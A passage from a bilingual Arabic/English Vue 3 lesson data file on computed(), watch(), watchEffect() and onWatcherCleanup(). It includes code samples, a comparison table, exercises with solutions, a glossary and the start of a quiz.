      "يتميّز **`watch(source, callback, options)`** بالتصريح الصريح لمصدر المراقبة: يكون كسولًا (Lazy) افتراضيًا، ويزوّدك بكلٍّ من القيمة الجديدة والسابقة `(newVal, oldVal)`، ويدعم خيارات دقيقة مثل `immediate: true` للتشغيل الفوري، و`once: true` (منذ Vue 3.4) للتشغيل مرة واحدة فقط عند أول تغيّر، و`deep: true` أو عمق رقمي محدّد مثل `deep: 2` (ميزة في **Vue 3.5**) لتقليل كلفة التتبع العميق.",
      "أما **`watchEffect()`** فينفّذ الدالة فورًا ويتتبّع تلقائيًا كل خاصية تفاعلية تُقرأ بشكل متزامن أثناء التنفيذ. ومع ذلك، فإن تشغيل طلبات `fetch` داخل مراقب دون إلغاء الطلب السابق يؤدي إلى **حالة سباق (Race Condition)** خطيرة قد تعرض بيانات استعلام قديم أو بيانات حساب مستخدم سابق بعد تبديل السياق! لهذا قدّمت **Vue 3.5** الدالة **`onWatcherCleanup()`** لتسجيل دالة تنظيف تلغي الطلب المتقادم فورًا عبر `AbortController` قبل بدء التشغيل التالي أو عند إلغاء تركيب المكوّن.",
    ],
    explanationEn: [
      "Reactive applications distinguish between **source-of-truth state** stored in `ref()` and **derived state** calculated from it (such as cart totals or filtered lists). Duplicating derived values into separate refs invites synchronization bugs. Instead, **`computed()`** produces a lazily evaluated, dependency-cached ref that only recomputes when a tracked reactive dependency actually changes.",
      "A core architectural rule in Vue is keeping `computed()` getters **strictly pure**: they must return a derived value without mutating reactive state, touching the DOM, or kicking off network calls. Whenever state changes must trigger **side effects**—such as fetching search results, persisting preferences, or managing timers—use **`watch()`** or **`watchEffect()`**.",
      "**`watch(source, callback, options)`** watches an explicit reactive source, is lazy by default, gives you both `(newVal, oldVal)`, and accepts fine-grained options: `immediate: true`, `once: true` (Vue 3.4+), `flush: 'pre' | 'post'`, and `deep: true` or a numeric depth like `deep: 2` (introduced in **Vue 3.5**) to cap deep traversal cost.",
      "By contrast, **`watchEffect()`** runs immediately and automatically tracks every reactive property read synchronously during execution. Crucially, launching async `fetch` requests inside any watcher without cancelling prior in-flight requests creates **race conditions** where slow stale responses overwrite fresh UI data (or leak a previous account's results after context switching). **Vue 3.5** introduces **`onWatcherCleanup()`** to register cleanup hooks—such as `controller.abort()`—automatically before every re-run and on component unmount.",
    ],
    sections: [
      {
        title: {
          ar: "التخزين المؤقت في `computed()` مقابل الدوال العادية ونقاء الحساب",
          en: "`computed()` dependency caching vs methods and getter purity",
        },
        paragraphs: {
          ar: [
            "إذا استدعيت دالة عادية مثل `{{ formatTotal() }}` داخل القالب، فستُنفَّذ الدالة في كل مرة يُعاد فيها تصيير المكوّن لأي سبب، حتى لو لم تتغيّر بيانات السلة إطلاقًا. أما الخاصية المحسوبة `computed()` فتخزّن الناتج مؤقتًا، وإذا أُعيد تصيير المكوّن بسبب حالة غير مرتبطة (مثل فتح قائمة جانبية)، تُعيد Vue النتيجة المخزّنة فورًا دون إعادة تنفيذ الحساب.",
            "أبقِ دوال `computed()` نقية دائمًا: تجنّب دوال المصفوفات التي تعدّل المصدر في مكانه مثل `items.value.sort()` أو `items.value.reverse()` داخل `computed`، واستبدلها بنسخة آمنة عبر `[...items.value].sort(...)` أو `items.value.toSorted(...)` حتى لا تسبّب حلقات تحديث لا نهائية أو آثارًا جانبية خفية.",
          ],
          en: [
            "Calling a plain method like `{{ formatTotal() }}` in a template re-executes it on every single component re-render, even when unrelated UI state changes. A `computed()` property caches its output based on its reactive dependencies and returns the cached result immediately until one of those dependencies mutates.",
            "Always keep `computed()` getters pure: never call in-place mutating array methods like `items.value.sort()` or `items.value.reverse()` directly on reactive source arrays inside a getter. Copy first (`[...items.value].sort(...)` or ES2023 `toSorted(...)`) to avoid hidden side effects and infinite update loops.",
          ],
        },
        code: {
          language: "vue",
          snippet: `<script setup lang="ts">
import { computed, ref } from "vue";

interface CourseItem {
  id: string;
  title: string;
  price: number;
}

const sidebarOpen = ref(false);
const courses = ref<CourseItem[]>([
  { id: "vue", title: "Vue 3 Architecture", price: 49 },
  { id: "ts", title: "TypeScript Mastery", price: 39 },
]);

// مخزّن مؤقتًا: تبديل sidebarOpen لن يعيد تشغيل sortedCourses أو totalPrice
const sortedCourses = computed(() =>
  [...courses.value].sort((a, b) => a.price - b.price),
);

const totalPrice = computed(() =>
  courses.value.reduce((sum, item) => sum + item.price, 0),
);
</script>

<template>
  <section>
    <button type="button" @click="sidebarOpen = !sidebarOpen">
      {{ sidebarOpen ? "Close Sidebar" : "Open Sidebar" }}
    </button>
    <p>Total: \${{ totalPrice }}</p>
    <ul>
      <li v-for="c in sortedCourses" :key="c.id">
        {{ c.title }} — \${{ c.price }}
      </li>
    </ul>
  </section>
</template>`,
          explanation: {
            ar: "نسخ المصفوفة `[...courses.value]` يمنع تعديل المصدر داخل `computed`، وتبقى النتيجة مخزّنة مؤقتًا عند تبديل `sidebarOpen`.",
            en: "Copying `[...courses.value]` keeps the getter pure without mutating source state, and toggling `sidebarOpen` reuses cached values without recomputing.",
          },
          expectedOutput:
            "Displays 'Total: $88' with courses sorted by ascending price; toggling the sidebar does not trigger recomputation of `sortedCourses` or `totalPrice`.",
        },
      },
      {
        title: {
          ar: "مراقبة المصادر الصريحة عبر `watch()` وخياراته (`immediate` و`deep` و`once`)",
          en: "Explicit observation with `watch()` sources and options (`immediate`, `deep`, `once`)",
        },
        paragraphs: {
          ar: [
            "يقبل الوسيط الأول في `watch()` أربعة أنواع من المصادر: مرجع `ref`، أو دالة getter مثل `() => filters.category` (وهي الطريقة الصحيحة لمراقبة خاصية مفردة داخل كائن `reactive`)، أو كائن `reactive` كامل (يُفعّل `deep` ضمنيًا)، أو مصفوفة من المصادر لمراقبة عدّة قيم معًا.",
            "يوفّر `watch()` خيارات تحكّم عالية الدقة: **`immediate: true`** لتشغيل رد النداء فورًا عند التهيئة، و**`once: true`** (منذ Vue 3.4) لإيقاف المراقب تلقائيًا بعد أول تغيّر، و**`flush: 'post'`** إذا احتجت لقراءة أبعاد DOM بعد انتهاء Vue من تحديث القالب، و**`deep: 2`** (ميزة **Vue 3.5**) لتقييد عمق التتبّع داخل الكائنات المتداخلة بدل المسح العميق غير المحدود.",
          ],
          en: [
            "The first argument to `watch()` accepts four source forms: a `ref`, a getter function such as `() => filters.category` (required when watching a single property of a `reactive` object), a reactive object (implicitly deep), or an array of multiple sources.",
            "`watch()` options give precise lifecycle control: **`immediate: true`** runs the callback right away, **`once: true`** (Vue 3.4+) stops watching after the first trigger, **`flush: 'post'`** defers the callback until after Vue patches the DOM, and **`deep: 2`** (**Vue 3.5+**) bounds deep traversal depth for nested objects instead of walking arbitrary depths.",
          ],
        },
        code: {
          language: "typescript",
          snippet: `import { reactive, ref, watch } from "vue";

const selectedCourseId = ref("vue-101");
const filters = reactive({
  level: "beginner",
  nestedMeta: { tag: "composition", revision: 1 },
});

// 1. راقب ref بقيم قديمة وجديدة
watch(selectedCourseId, (nextId, prevId) => {
  console.log(\`Switched course: \${prevId} -> \${nextId}\`);
});

// 2. راقب خاصية تفاعلية واحدة عبر جالب + شغّل مرة فقط
watch(
  () => filters.level,
  (nextLevel) => {
    console.log("First level change recorded:", nextLevel);
  },
  { once: true },
);

// 3. خيار عمق رقمي Vue 3.5: يتتبع حتى عمق 2 بأمان
watch(
  () => filters.nestedMeta,
  (meta) => {
    console.log("Metadata updated:", meta.tag, meta.revision);
  },
  { deep: 2, immediate: true },
);`,
          explanation: {
            ar: "تُراقَب الخاصية `filters.level` بدالة getter لأن تمرير القيمة `filters.level` مباشرةً يمرّر سلسلة نصية ثابتة غير تفاعلية. كما يحدّد `deep: 2` عمق التتبّع في Vue 3.5.",
            en: "Watching `() => filters.level` via a getter tracks property updates (passing `filters.level` directly would pass a static string), while `deep: 2` caps traversal depth in Vue 3.5.",
          },
          expectedOutput:
            "Logs initial metadata immediately, logs 'First level change recorded' only on the first level update, and logs previous/next IDs whenever selectedCourseId changes.",
        },
        table: {
          title: {
            ar: "مقارنة شاملة: `computed` مقابل `watch` مقابل `watchEffect`",
            en: "Comparison: `computed` vs `watch` vs `watchEffect`",
          },
          headers: {
            ar: ["المعيار", "`computed()`", "`watch()`", "`watchEffect()`"],
            en: ["Criterion", "`computed()`", "`watch()`", "`watchEffect()`"],
          },
          rows: [
            {
              cellsAr: [
                "الهدف الأساسي",
                "اشتقاق قيمة جديدة مخزّنة مؤقتًا",
                "تنفيذ أثر جانبي عند تغيّر مصدر محدّد",
                "تنفيذ أثر جانبي مع تتبّع تلقائي للتبعيات",
              ],
              cellsEn: [
                "Primary purpose",
                "Derive a cached reactive value",
                "Run side effects on explicit source changes",
                "Run side effects with automatic dependency tracking",
              ],
            },
            {
              cellsAr: [
                "التنفيذ الأولي",
                "كسول (عند أول قراءة فقط)",
                "كسول افتراضيًا (إلا مع `immediate: true`)",
                "فوري دائمًا لجمع التبعيات",
              ],
              cellsEn: [
                "Initial execution",
                "Lazy (evaluates only when read)",
                "Lazy by default (unless `immediate: true`)",
                "Always runs immediately to collect deps",
              ],
            },
            {
              cellsAr: [
                "الوصول للقيمة السابقة",
                "لا (في Vue 3.4+ يُمرَّر السابق للـ getter اختياريًا)",
                "نعم `(newVal, oldVal)`",
                "لا",
              ],
              cellsEn: [
                "Previous value access",
                "Optional previous parameter in Vue 3.4+",
                "Yes: `(newVal, oldVal)`",
                "No",
              ],
            },
            {
              cellsAr: [
                "الآثار الجانبية وطلبات API",
                "ممنوعة (يجب أن يبقى نقيًا)",
                "مناسبة ومصمَّمة لها",
                "مناسبة (مع تنظيف عبر `onWatcherCleanup`)",
              ],
              cellsEn: [
                "Side effects / async fetches",
                "Forbidden (must remain pure)",
                "Intended use case",
                "Intended use case (pair with `onWatcherCleanup`)",
              ],
            },
          ],
        },
      },
      {
        title: {
          ar: "التتبّع التلقائي في `watchEffect()` وحدود التزامن قبل `await`",
          en: "Auto-tracking in `watchEffect()` and synchronous tracking boundaries before `await`",
        },
        paragraphs: {
          ar: [
            "يقلّل `watchEffect()` الشيفرة المكرّرة عندما يعتمد الأثر الجانبي على عدة متغيّرات تفاعلية معًا (مثل استعلام بحث، رقم صفحة، وفلتر تصنيف)؛ لأن Vue تتتبّع تلقائيًا كل متغيّر تفاعلي يُقرأ داخل الدالة وتُعيد تشغيلها متى تغيّر أيٌّ منها.",
            "ومع ذلك، توجد قاعدة تقنية دقيقة لا غنى عن فهمها: **يتتبّع `watchEffect()` فقط التبعيات التي تُقرأ بشكل متزامن قبل أول عبارة `await`**. أي قراءة لـ `ref.value` بعد `await` تقع خارج نافذة التتبع المتزامن لـ Vue ولن تسبّب إعادة تشغيل المراقب عند تغيّرها لاحقًا. لذا اقرأ دائمًا جميع قيم الـ `ref` المطلوبة في أعلى الدالة قبل أي عملية غير متزامنة.",
          ],
          en: [
            "`watchEffect()` removes boilerplate whenever a side effect depends on multiple reactive inputs (such as a search query, page number, and category filter): Vue automatically tracks every reactive property accessed during execution and re-runs whenever any of them changes.",
            "However, remember one crucial rule: **`watchEffect()` only tracks reactive reads performed synchronously before the first `await`**. Any `ref.value` read after an `await` resumes outside Vue's synchronous tracking context and will NOT trigger re-runs. Always capture every needed reactive value at the top of the effect before awaiting anything.",
          ],
        },
        code: {
          language: "typescript",
          snippet: `import { ref, watchEffect } from "vue";

const courseSlug = ref("vue-foundations");
const locale = ref<"ar" | "en">("ar");

watchEffect(async () => {
  // جيد: اقرأ كل الاعتماديات التفاعلية تزامنيًا قبل أي await
  const currentSlug = courseSlug.value;
  const currentLocale = locale.value;

  await Promise.resolve(); // حد async محاكى

  // لو قُرئ locale.value هنا فقط (بعد await)، تغييرات locale لن تعيد الإطلاق!
  console.log(\`Loading syllabus for \${currentSlug} [\${currentLocale}]\`);
});`,
          explanation: {
            ar: "قراءة `courseSlug.value` و`locale.value` قبل `await` تضمن تسجيل كليهما كتبعيتين نشطتين داخل `watchEffect()`.",
            en: "Reading both `courseSlug.value` and `locale.value` prior to `await` guarantees Vue tracks both as reactive dependencies.",
          },
          expectedOutput:
            "Logs 'Loading syllabus for vue-foundations [ar]' immediately, and re-runs whenever either `courseSlug` or `locale` changes.",
        },
      },
      {
        title: {
          ar: "تنظيف الآثار وإلغاء الطلبات المتقادمة عبر `onWatcherCleanup()` في Vue 3.5",
          en: "Cleaning up side effects and aborting stale fetches with Vue 3.5 `onWatcherCleanup()`",
        },
        paragraphs: {
          ar: [
            "تخيّل أن المستخدم كتب `\"vu\"` ثم أضاف سريعًا `\"vue 3\"` في صندوق البحث. أطلق التطبيق طلبين غير متزامنين، لكن الشبكة أرجعت رد الطلب الأول (`\"vu\"`) *بعد* وصول رد الطلب الثاني (`\"vue 3\"`). بدون آلية إلغاء، ستكتب الاستجابة الأبطأ والأقدم فوق النتائج الصحيحة — وهي ثغرة **حالة السباق (Race Condition)** الكلاسيكية.",
            "قدّمت **Vue 3.5** الدالة **`onWatcherCleanup()`** (المستوردة من `'vue'`) لتسجيل دالة تنظيف ترتبط تلقائيًا بالمراقب النشط حاليًا (`watch` أو `watchEffect`). تُستدعى دالة التنظيف مباشرةً قبل إعادة تشغيل المراقب وعند إلغاء تركيب المكوّن، مما يتيح استدعاء `controller.abort()` لإلغاء طلبات `fetch` المتقادمة أو إزالة مستمعي الأحداث والمؤقتات ومنع تسرب الذاكرة. وكما في التتبع، يجب استدعاء `onWatcherCleanup()` **متزامنًا قبل أول `await`**.",
          ],
          en: [
            "Imagine a user typing `\"vu\"` and immediately typing `\"vue 3\"` in a search box. Two async requests fly out, and the slower network response for `\"vu\"` arrives *after* `\"vue 3\"`. Without cancellation, the stale response overwrites the newer UI state—a classic **race condition** that can also expose outdated data across account or route switches.",
            "**Vue 3.5** introduces **`onWatcherCleanup()`** (imported from `'vue'`) to register a cleanup callback tied to the currently executing `watch` or `watchEffect`. Vue invokes that cleanup automatically right before the next run and upon component unmount, letting you call `controller.abort()` to cancel stale `fetch` calls and clear timers cleanly. Like dependency tracking, call `onWatcherCleanup()` **synchronously before any `await`**.",
          ],
        },
        code: {
          language: "vue",
          snippet: `<script setup lang="ts">
import { onWatcherCleanup, ref, watchEffect } from "vue";

interface SearchResult {
  id: string;
  title: string;
}

const query = ref("");
const results = ref<SearchResult[]>([]);
const isLoading = ref(false);
const errorMessage = ref("");

watchEffect(async () => {
  const term = query.value.trim();
  if (!term) {
    results.value = [];
    errorMessage.value = "";
    return;
  }

  const controller = new AbortController();

  // Vue 3.5+: سجّل التنظيف تزامنيًا قبل await
  onWatcherCleanup(() => {
    controller.abort();
  });

  isLoading.value = true;
  errorMessage.value = "";

  try {
    const response = await fetch(
      \`/api/courses/search?q=\${encodeURIComponent(term)}\`,
      { signal: controller.signal },
    );
    if (!response.ok) {
      throw new Error(\`Request failed with status \${response.status}\`);
    }
    results.value = (await response.json()) as SearchResult[];
  } catch (err) {
    // تجاهل إلغاءات مقصودة سببتها استعلامات أحدث أو فك مكوّن
    if (err instanceof DOMException && err.name === "AbortError") {
      return;
    }
    errorMessage.value = "Unable to load search results.";
  } finally {
    if (!controller.signal.aborted) {
      isLoading.value = false;
    }
  }
});
</script>

<template>
  <section class="search-panel">
    <input v-model="query" type="search" placeholder="Search courses..." />
    <p v-if="isLoading">Searching...</p>
    <p v-else-if="errorMessage" role="alert">{{ errorMessage }}</p>
    <ul>
      <li v-for="item in results" :key="item.id">{{ item.title }}</li>
    </ul>
  </section>
</template>`,
          explanation: {
            ar: "عند تغيّر `query` قبل اكتمال الطلب السابق، تستدعي Vue دالة `onWatcherCleanup` تلقائيًا لإلغاء الطلب القديم عبر `controller.abort()` وتجاهل `AbortError` بهدوء.",
            en: "Whenever `query` changes mid-flight, Vue runs `onWatcherCleanup` to abort the obsolete request via `controller.abort()` and silently ignores the expected `AbortError`.",
          },
          expectedOutput:
            "Rapidly typing cancels superseded HTTP requests cleanly so only the latest query's results render, and unmounting aborts any pending fetch.",
        },
        callout: {
          kind: "security",
          title: {
            ar: "أمان وموثوقية الطلبات غير المتزامنة: ألغِ الطلبات المتقادمة وتجنّب تسريب البيانات",
            en: "Async safety & security: abort stale fetches to prevent data leaks and race conditions",
          },
          body: {
            ar: "في لوحات التحكم متعددة السياقات (مثل التبديل بين مشاريع أو ملفات مستخدمين مختلفين)، قد يؤدي عدم إلغاء طلب `fetch` سابق عبر `onWatcherCleanup()` و`AbortController` إلى عرض بيانات سياق سابق داخل السياق الجديد بالخطأ. كذلك تجنّب أبدًا تسجيل الرموز السرية أو كلمات المرور عبر `console.log` داخل المراقبات، واستخدم `encodeURIComponent()` دائمًا عند تمرير مدخلات المستخدم كمعاملات استعلام URL.",
            en: "In multi-tenant or multi-profile views, failing to cancel stale `fetch` calls via `onWatcherCleanup()` and `AbortController` can cause responses from a previous user or workspace context to render inside the new view. Always abort superseded requests, encode query parameters with `encodeURIComponent()`, and never log auth tokens or passwords inside watchers.",
          },
        },
      },
    ],
    pitfalls: [
      {
        kind: "warning",
        title: {
          ar: "تعديل حالة تفاعلية أو إطلاق `fetch` داخل `computed()`",
          en: "Mutating reactive state or triggering `fetch` inside `computed()`",
        },
        body: {
          ar: "دوال `computed()` مخصّصة لاشتقاق القيم النقية فقط. تعديل متغيّر تفاعلي داخلها قد يخلق حلقة تحديث لا نهائية، وإطلاق طلبات غير متزامنة داخلها لا يعمل لأن `computed` متزامن ويجب أن يُعيد القيمة مباشرةً. انقل أي أثر جانبي إلى `watch()` أو `watchEffect()`.",
          en: "`computed()` getters are strictly for synchronous, pure derivation. Mutating reactive state inside them can trigger infinite update loops, and async calls cannot return resolved data synchronously. Move all side effects into `watch()` or `watchEffect()`.",
        },
      },
      {
        kind: "warning",
        title: {
          ar: "استدعاء `onWatcherCleanup()` أو قراءة `ref.value` بعد `await` داخل `watchEffect()`",
          en: "Calling `onWatcherCleanup()` or reading `ref.value` after `await` in `watchEffect()`",
        },
        body: {
          ar: "بمجرد الوصول إلى `await` تتوقف الدالة المتزامنة ويُفقد سياق المراقب النشط في Vue. استدعاء `onWatcherCleanup()` بعد `await` يُطلق تحذيرًا ولن يُسجّل دالة التنظيف، وقراءة `ref.value` بعد `await` لن تُتتبَّع. ضع قراءة التبعيات وتسجيل التنظيف دائمًا قبل أي `await`.",
          en: "Once an async function hits `await`, Vue's synchronous watcher context ends. Calling `onWatcherCleanup()` after `await` emits a warning and fails to register, and any `ref.value` read after `await` is untracked. Always read dependencies and register cleanup before the first `await`.",
        },
      },
    ],
    exercises: [
      {
        title: {
          ar: "تمرين 1: حاسبة تقديرات طلابية بخصائص `computed()` نقية",
          en: "Exercise 1: Student grade calculator using pure `computed()` properties",
        },
        prompt: {
          ar: "أنشئ مكوّن SFC يحتفظ بمصفوفة درجات `scores = ref<number[]>([85, 92, 78])` ويحسب عبر `computed()` كلًا من: المتوسط (`average`)، وأعلى درجة (`highest`) دون تعديل المصفوفة الأصلية، والتقدير الحرفي (`letterGrade`: A/B/C/F).",
          en: "Create an SFC holding `scores = ref<number[]>([85, 92, 78])` and derive three pure `computed()` properties: `average`, `highest` (without mutating the source array), and `letterGrade` (`A`/`B`/`C`/`F`).",
        },
        requirements: {
          ar: [
            "تعامل بأمان مع حالة المصفوفة الفارغة بحيث يُرجع `average` القيمة `0` و`highest` القيمة `null`.",
            "لا تستخدم `.sort()` مباشرةً على `scores.value`.",
            "أضف نموذجًا صغيرًا لإضافة درجة جديدة بين `0` و`100`.",
          ],
          en: [
            "Handle an empty array safely (`average` returns `0`, `highest` returns `null`).",
            "Do not mutate `scores.value` in place with `.sort()`.",
            "Include a small form to append a valid score between `0` and `100`.",
          ],
        },
        hint: {
          ar: "يمكن حساب `highest` بنقاء عبر `Math.max(...scores.value)` بعد التأكد من أن `scores.value.length > 0`.",
          en: "Compute `highest` purely with `Math.max(...scores.value)` after guarding `scores.value.length > 0`.",
        },
        solution: {
          language: "vue",
          code: `<script setup lang="ts">
import { computed, ref } from "vue";

const scores = ref<number[]>([85, 92, 78]);
const newScore = ref<number | null>(null);

const average = computed<number>(() => {
  if (scores.value.length === 0) return 0;
  const total = scores.value.reduce((sum, s) => sum + s, 0);
  return Math.round((total / scores.value.length) * 10) / 10;
});

const highest = computed<number | null>(() =>
  scores.value.length > 0 ? Math.max(...scores.value) : null,
);

const letterGrade = computed<"A" | "B" | "C" | "F">(() => {
  if (average.value >= 90) return "A";
  if (average.value >= 80) return "B";
  if (average.value >= 70) return "C";
  return "F";
});

function addScore(): void {
  if (newScore.value === null || newScore.value < 0 || newScore.value > 100) {
    return;
  }
  scores.value.push(newScore.value);
  newScore.value = null;
}
</script>

<template>
  <section class="grade-summary">
    <p>Average: {{ average }} ({{ letterGrade }})</p>
    <p v-if="highest !== null">Highest Score: {{ highest }}</p>
    <form @submit.prevent="addScore">
      <input v-model.number="newScore" type="number" min="0" max="100" placeholder="0-100" />
      <button type="submit">Add Score</button>
    </form>
  </section>
</template>`,
          explanation: {
            ar: "كل خصائص `computed` نقية ومخزّنة مؤقتًا وتعتمد `letterGrade` تلقائيًا على `average` دون تكرار منطق الجمع.",
            en: "All three `computed` getters remain pure and cached, and `letterGrade` composes directly on top of `average`.",
          },
        },
      },
      {
        title: {
          ar: "تمرين 2: بحث متأخر (Debounced) مع إلغاء الطلبات عبر `watch()` و`onWatcherCleanup()`",
          en: "Exercise 2: Debounced search with stale request cancellation via `watch()` and `onWatcherCleanup()`",
        },
        prompt: {
          ar: "اكتب Composable باسم `useDebouncedSearch(query: Ref<string>, delayMs = 300)` يراقب `query` باستخدام `watch()`، ويؤجّل طلب `fetch` بمقدار `delayMs`، ويلغي كلًا من المؤقت (`clearTimeout`) وطلب الشبكة الجاري (`controller.abort()`) داخل `onWatcherCleanup()` عند تغيّر البحث سريعًا.",
          en: "Write a `useDebouncedSearch(query: Ref<string>, delayMs = 300)` composable that watches `query`, debounces `fetch` by `delayMs`, and cleans up both the pending timer (`clearTimeout`) and any in-flight HTTP request (`controller.abort()`) inside `onWatcherCleanup()`.",
        },
        requirements: {
          ar: [
            "استدعِ `onWatcherCleanup()` بشكل متزامن داخل رد نداء `watch()`.",
            "مرّر `encodeURIComponent(trimmed)` في رابط الاستعلام و`{ signal: controller.signal }` إلى `fetch`.",
            "أرجع `results` و`isLoading` محميَّين بـ `readonly()`.",
          ],
          en: [
            "Register `onWatcherCleanup()` synchronously inside the `watch()` callback.",
            "Encode the query with `encodeURIComponent(trimmed)` and pass `{ signal: controller.signal }` to `fetch`.",
            "Return `results` and `isLoading` wrapped in `readonly()`.",
          ],
        },
        hint: {
          ar: "أنشئ `controller` و`timerId = setTimeout(...)` ثم ألغِ كليهما داخل `onWatcherCleanup(() => { clearTimeout(timerId); controller.abort(); })`.",
          en: "Create both `controller` and `timerId = setTimeout(...)`, then clear both inside `onWatcherCleanup(() => { clearTimeout(timerId); controller.abort(); })`.",
        },
        solution: {
          language: "typescript",
          code: `import { onWatcherCleanup, readonly, ref, watch, type Ref } from "vue";

export function useDebouncedSearch<T>(query: Ref<string>, delayMs = 300) {
  const results = ref<T[]>([]) as Ref<T[]>;
  const isLoading = ref(false);

  watch(query, (nextQuery) => {
    const trimmed = nextQuery.trim();
    if (!trimmed) {
      results.value = [];
      isLoading.value = false;
      return;
    }

    const controller = new AbortController();
    isLoading.value = true;

    const timerId = setTimeout(async () => {
      try {
        const res = await fetch(\`/api/search?q=\${encodeURIComponent(trimmed)}\`, {
          signal: controller.signal,
        });
        if (!res.ok) throw new Error(\`HTTP \${res.status}\`);
        results.value = (await res.json()) as T[];
      } catch (err) {
        if (!(err instanceof DOMException && err.name === "AbortError")) {
          results.value = [];
        }
      } finally {
        if (!controller.signal.aborted) {
          isLoading.value = false;
        }
      }
    }, delayMs);

    onWatcherCleanup(() => {
      clearTimeout(timerId);
      controller.abort();
    });
  });

  return {
    results: readonly(results),
    isLoading: readonly(isLoading),
  };
}`,
          explanation: {
            ar: "يمنع التنظيف المزدوج (`clearTimeout` و`controller.abort()`) إطلاق طلبات غير ضرورية أثناء الكتابة ويلغي أي طلب سابق لم يكتمل بعد، مع حماية المخرجات عبر `readonly()`.",
            en: "Cleaning up both `timerId` and `controller` prevents redundant requests during typing and aborts superseded fetches, while `readonly()` protects exported state.",
          },
        },
      },
    ],
    takeawaysAr: [
      "استخدم `computed()` للقيم المشتقّة للاستفادة من التخزين المؤقت حسب التبعيات بدل إعادة الحساب في كل تصيير.",
      "حافظ على نقاء دوال `computed()` دائمًا دون تعديل حالة أو استدعاءات غير متزامنة.",
      "اختر `watch()` عندما تحتاج مصدرًا صريحًا وقيمة سابقة أو خيارات مثل `immediate` و`once` و`deep: N`.",
      "اختر `watchEffect()` للتتبّع التلقائي وتذكّر قراءة جميع التبعيات متزامنًا قبل أول `await`.",
      "استخدم `onWatcherCleanup()` (Vue 3.5+) مع `AbortController` لإلغاء الطلبات المتقادمة ومنع حالات السباق وتسرب الذاكرة.",
    ],
    takeawaysEn: [
      "Use `computed()` for derived values to benefit from reactive dependency caching instead of recomputing on every render.",
      "Keep `computed()` getters strictly pure—no state mutations, DOM edits, or async side effects.",
      "Use `watch()` when you need explicit sources, previous values, or options like `immediate`, `once`, and Vue 3.5 numeric `deep`.",
      "Use `watchEffect()` for automatic dependency tracking, reading all reactive inputs synchronously before any `await`.",
      "Register cleanup with Vue 3.5's `onWatcherCleanup()` and `AbortController` to abort stale fetches and prevent race conditions.",
    ],
    glossary: [
      {
        term: "`computed()`",
        definition: {
          ar: "خاصية تفاعلية مشتقّة تخزّن ناتجها مؤقتًا ولا تُعيد حسابه إلا عند تغيّر إحدى التبعيات التفاعلية المقروءة بداخلها.",
          en: "A cached, lazily evaluated reactive getter that recomputes only when one of its tracked reactive dependencies changes.",
        },
      },
      {
        term: "`watch()`",
        definition: {
          ar: "مراقب صريح وكسول افتراضيًا ينفّذ أثرًا جانبيًا عند تغيّر مصدر محدّد مع إتاحة القيمتين الجديدة والسابقة.",
          en: "An explicit, lazy-by-default observer that runs side-effect callbacks with `(newVal, oldVal)` when watched sources change.",
        },
      },
      {
        term: "`watchEffect()`",
        definition: {
          ar: "مراقب يعمل فورًا ويتتبّع تلقائيًا كل تبعية تفاعلية تُقرأ بشكل متزامن أثناء تنفيذه.",
          en: "An eager reactive effect that automatically tracks every reactive dependency read synchronously during execution.",
        },
      },
      {
        term: "`onWatcherCleanup()`",
        definition: {
          ar: "دالة في Vue 3.5+ تسجّل دالة تنظيف للمراقب النشط لتُنفَّذ قبل إعادة تشغيله أو عند إلغاء تركيب المكوّن.",
          en: "A Vue 3.5+ API registering a cleanup callback on the active watcher, invoked before re-runs and upon unmount.",
        },
      },
      {
        term: "Race Condition",
        definition: {
          ar: "خلل تزامن يحدث عندما يصل رد طلب قديم أبطأ بعد رد طلب أحدث فيطغى على الحالة الصحيحة في الواجهة.",
          en: "A concurrency bug where an older, slower async response resolves after a newer one and overwrites fresh UI state.",
        },
      },
    ],
    playgroundMode: "readonly",
    code: `<script setup lang="ts">
import { computed, onWatcherCleanup, ref, watch, watchEffect } from "vue";

interface LessonSummary {
  id: string;
  title: string;
  minutes: number;
}

const track = ref<"fundamentals" | "architecture">("fundamentals");
const search = ref("");
const lessons = ref<LessonSummary[]>([
  { id: "l-1", title: "SFC & <script setup>", minutes: 50 },
  { id: "l-2", title: "Reactivity with ref() and reactive()", minutes: 55 },
  { id: "l-3", title: "Computed, watch, and watchEffect", minutes: 55 },
]);
const syncStatus = ref("Idle");

// حالة مشتقة مخزنة نقية
const filteredLessons = computed(() => {
  const term = search.value.trim().toLowerCase();
  if (!term) return lessons.value;
  return lessons.value.filter((item) => item.title.toLowerCase().includes(term));
});

const totalMinutes = computed(() =>
  filteredLessons.value.reduce((sum, item) => sum + item.minutes, 0),
);

// مراقب صريح بقيم قديمة/جديدة
watch(track, (nextTrack, prevTrack) => {
  syncStatus.value = \`Switched track from \${prevTrack} to \${nextTrack}\`;
});

// أثر متتبع تلقائيًا بـonWatcherCleanup في Vue 3.5 + AbortController
watchEffect(async () => {
  const activeTrack = track.value;
  const controller = new AbortController();

  onWatcherCleanup(() => {
    controller.abort();
  });

  try {
    // جلب async قابل للإلغاء محاكى
    await new Promise<void>((resolve, reject) => {
      const id = setTimeout(resolve, 150);
      controller.signal.addEventListener("abort", () => {
        clearTimeout(id);
        reject(new DOMException("Aborted", "AbortError"));
      });
    });
    syncStatus.value = \`Synced track: \${activeTrack}\`;
  } catch (err) {
    if (!(err instanceof DOMException && err.name === "AbortError")) {
      syncStatus.value = "Sync failed";
    }
  }
});
</script>

<template>
  <section class="curriculum-explorer">
    <select v-model="track">
      <option value="fundamentals">Fundamentals</option>
      <option value="architecture">Architecture</option>
    </select>
    <input v-model.trim="search" type="search" placeholder="Filter lessons..." />

    <p>{{ syncStatus }} — Total Duration: {{ totalMinutes }} min</p>

    <ul>
      <li v-for="lesson in filteredLessons" :key="lesson.id">
        {{ lesson.title }} ({{ lesson.minutes }} min)
      </li>
    </ul>
  </section>
</template>`,
    quiz: [
      {
        questionAr:
          "ما الميزة الأساسية لاستخدام `computed()` مقارنةً باستدعاء دالة عادية داخل `<template>`؟",
        questionEn:
          "What is the primary benefit of using `computed()` instead of calling a plain method inside `<template>`?",
        optionsAr: [
          "`computed()` ينفّذ طلبات الشبكة تلقائيًا في الخلفية",
          "`computed()` يخزّن الناتج مؤقتًا ولا يعيد الحساب إلا عند تغيّر تبعياته التفاعلية",
          "`computed()` يعمل فقط مرة واحدة طوال عمر التطبيق ولا يتحدّث أبدًا",
          "الدوال العادية لا يمكنها قراءة `ref()`",
        ],
        optionsEn: [
          "`computed()` automatically performs background network requests",
          "`computed()` caches its result and only recomputes when its tracked reactive dependencies change",
          "`computed()` runs only once for the app lifetime and never updates",
          "Plain methods cannot read `ref()` values",
        ],
        answer: 1,
